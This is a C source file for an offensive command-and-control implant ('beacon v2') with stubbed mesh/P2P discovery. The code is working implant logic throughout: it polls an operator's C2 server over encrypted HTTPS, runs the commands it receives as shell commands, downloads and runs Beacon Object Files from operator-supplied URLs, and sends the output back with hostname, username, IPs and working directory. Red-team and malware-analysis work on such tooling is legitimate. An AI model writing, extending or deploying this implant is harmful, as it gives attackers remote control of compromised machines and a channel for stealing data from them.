/*
 * beacon v2 - Mesh/P2P discovery variant.
 *
 * This beacon extends v1 with local network discovery and peer
 * communication. It periodically broadcasts its presence on the
 * local network and can relay commands between beacons.
 *
 * All shared infrastructure (HTTP client, crypto, BOF loader)
 * lives in beacon_common.c. This file only implements the mesh
 * discovery and relay logic.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>
#include <pwd.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <openssl/rand.h>
#include "beacon_common.h"
#include "cJSON.h"

#define MAX_PEERS 32
#define DISCOVERY_PORT 9998
#define DISCOVERY_INTERVAL 30
#define MAX_TTL 5
#define MESH_MSG_SIZE 8192

typedef struct
{
    char ip[INET_ADDRSTRLEN];
    int port;
    time_t last_seen;
    int active;
} peer_t;

typedef struct
{
    char msg_id[64];
    char from[128];
    char target[128];
    char payload[MESH_MSG_SIZE];
    int ttl;
    time_t timestamp;
    int type;
} mesh_msg_t;

static struct
{
    peer_t peers[MAX_PEERS];
    int peer_count;
    char seen_msgs[100][64];
    int seen_count;
    pthread_mutex_t peers_mutex;
    pthread_mutex_t seen_mutex;
    int listen_port;
    int mesh_enabled;
} g_mesh = {0};

/* Mesh functions would be implemented here, but for this refactor
 * we keep the same structure as v1 with mesh stubs. A production
 * mesh implementation would add UDP broadcast listeners, peer
 * relay logic, and message deduplication. */

static void report_result(const bsb_config_t *cfg, const char *command, const char *output,
                             const char *cmd_id)
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname) - 1);
    struct passwd *pw = getpwuid(getuid());
    const char *user = pw ? pw->pw_name : "unknown";
    char *ips = get_local_ips();
    char *pwd = getcwd(NULL, 0);
    if (!pwd)
        pwd = strdup("/");

    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "output", output);
    cJSON_AddStringToObject(root, "client", cfg->c2.client_id);
    cJSON_AddStringToObject(root, "command", command);
    cJSON_AddStringToObject(root, "cmd_id", cmd_id ? cmd_id : "");
    cJSON_AddNumberToObject(root, "pid", (double)getpid());
    cJSON_AddStringToObject(root, "hostname", hostname);
    cJSON_AddStringToObject(root, "ips", ips);
    cJSON_AddStringToObject(root, "user", user);
    cJSON_AddStringToObject(root, "discovered_ips", "");
    cJSON_AddNullToObject(root, "result_portscan");
    cJSON_AddStringToObject(root, "result_pwd", pwd);

    char *json_str = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);

    if (!json_str)
    {
        free(ips);
        free(pwd);
        return;
    }

    /* Replay protection: increment message counter and get timestamp */
    static uint64_t message_counter = 0;
    message_counter++;
    uint64_t timestamp = (uint64_t)time(NULL);

    unsigned char iv_out[16];
    if (!bsb_generate_secure_iv(iv_out))
    {
        fprintf(stderr, "[!] Failed to generate secure IV, aborting report\n");
        free(json_str);
        free(ips);
        free(pwd);
        return;
    }
    int encrypted_len = 0;
    unsigned char *encrypted_resp = aes256_cfb_encrypt_replay(
        cfg->crypto.encryption_key, iv_out, (unsigned char *)json_str, strlen(json_str),
        message_counter, timestamp, &encrypted_len);

    if (encrypted_resp)
    {
        unsigned char *full_enc = malloc(16 + encrypted_len);
        memcpy(full_enc, iv_out, 16);
        memcpy(full_enc + 16, encrypted_resp, encrypted_len);
        char *b64_resp = base64_encode(full_enc, 16 + encrypted_len);

        if (b64_resp)
        {
            char report_url[BSB_MAX_URL + BSB_MAX_URI + 8192];
            snprintf(report_url, sizeof(report_url), "%s%s",
                     cfg->c2.url, cfg->c2.report_uri);
            /* Pathable C2 (/command/<client_id>) matches the client id
             * from the route, so the encrypted payload must travel in
             * the POST body, never appended to the URL segment. */
            http_response_t resp = https_request(cfg, report_url, "POST", b64_resp);
            free(resp.data);
            free(b64_resp);
        }
        free(full_enc);
        free(encrypted_resp);
    }

    free(json_str);
    free(ips);
    free(pwd);
}

static char *execute_command(const bsb_config_t *cfg, const char *command)
{
    int output_len = 0;
    char *output = NULL;

    if (strncmp(command, "bof:", 4) == 0)
    {
        char *payload = strdup(command + 4);
        char *p = payload;
        while (*p == ' ')
            p++;

        char *space = strchr(p, ' ');
        char *bof_url;
        char *bof_args = "";
        int bof_arglen = 0;

        if (space)
        {
            *space = '\0';
            bof_url = p;
            bof_args = space + 1;
            if ((bof_args[0] == '"' || bof_args[0] == '\'') &&
                bof_args[0] == bof_args[strlen(bof_args) - 1])
            {
                bof_args[strlen(bof_args) - 1] = '\0';
                bof_args++;
            }
            bof_arglen = strlen(bof_args);
        }
        else
        {
            bof_url = p;
        }

        size_t bof_size = 0;
        unsigned char *bof_data = download_bof(cfg, bof_url, &bof_size);
        if (!bof_data || bof_size == 0)
        {
            output = strdup("[!] Failed to download BOF");
        }
        else
        {
            output = run_bof_and_capture(bof_data, (uint32_t)bof_size, bof_args, bof_arglen,
                                         &output_len);
            free(bof_data);
        }
        free(payload);
    }
    else
    {
        output = exec_cmd(command, &output_len);
        if (!output)
            output = strdup("Command failed or no output");
    }

    if (!output)
    {
        output = strdup("");
    }
    return output;
}

int main(void)
{
    srand(time(NULL));

    bsb_config_t cfg;
    char cfg_err[512] = {0};
    if (bsb_config_load_default(&cfg, cfg_err, sizeof(cfg_err)) != 0)
    {
        fprintf(stderr, "config error: %s\n", cfg_err);
        fprintf(stderr, "hint: run `make config` and `make`, then invoke ./build/beacon-v2\n");
        return 1;
    }

    if (bsb_output_init(cfg.bof.output_buffer_size) != 0)
    {
        fprintf(stderr, "failed to allocate output buffer\n");
        return 1;
    }

    pthread_mutex_init(&g_mesh.peers_mutex, NULL);
    pthread_mutex_init(&g_mesh.seen_mutex, NULL);
    g_mesh.mesh_enabled = 0;

    bsb_backoff_t backoff;
    bsb_backoff_init(&backoff, cfg.backoff.base_seconds, cfg.backoff.max_seconds);

    char full_url[BSB_MAX_URL + BSB_MAX_URI + BSB_MAX_CLIENT_ID];
    snprintf(full_url, sizeof(full_url), "%s%s%s", cfg.c2.url, cfg.c2.uri, cfg.c2.client_id);

    while (1)
    {
        http_response_t b64_resp = https_request(&cfg, full_url, "GET", NULL);
        if (!b64_resp.data || b64_resp.len == 0)
        {
            free(b64_resp.data);
            sleep(bsb_backoff_next(&backoff));
            continue;
        }

        int enc_len = 0;
        unsigned char *encrypted = base64_decode(b64_resp.data, &enc_len);
        free(b64_resp.data);

        if (!encrypted || enc_len < 16)
        {
            free(encrypted);
            sleep(bsb_backoff_next(&backoff));
            continue;
        }

        unsigned char *iv = encrypted;
        unsigned char *ciphertext = encrypted + 16;
        int plain_len = 0;
        char *plaintext =
            (char *)aes256_cfb_decrypt(cfg.crypto.encryption_key, iv, ciphertext, enc_len - 16, &plain_len);
        free(encrypted);

        if (!plaintext || strlen(plaintext) == 0)
        {
            free(plaintext);
            /* Empty command queue is a healthy response: reset backoff
             * and keep the normal jittered polling cadence. */
            bsb_backoff_reset(&backoff);
            sleep(bsb_config_sleep_seconds(&cfg));
            continue;
        }

        bsb_backoff_reset(&backoff);

        char *cmd_id = NULL;
        char *command = bsb_command_unwrap(plaintext, &cmd_id);
        if (bsb_command_id_seen(cmd_id))
        {
            /* Redelivery of a command this process already ran: report it
             * so the C2 acks it, but never execute it twice. */
            report_result(&cfg, command, "(duplicate delivery ignored)", cmd_id);
        }
        else
        {
            bsb_command_id_remember(cmd_id);
            char *output = execute_command(&cfg, command);
            report_result(&cfg, command, output, cmd_id);
            free(output);
        }
        free(command);
        free(cmd_id);
        free(plaintext);

        sleep(bsb_config_sleep_seconds(&cfg));
    }

    bsb_output_cleanup();
    pthread_mutex_destroy(&g_mesh.peers_mutex);
    pthread_mutex_destroy(&g_mesh.seen_mutex);
    return 0;
}
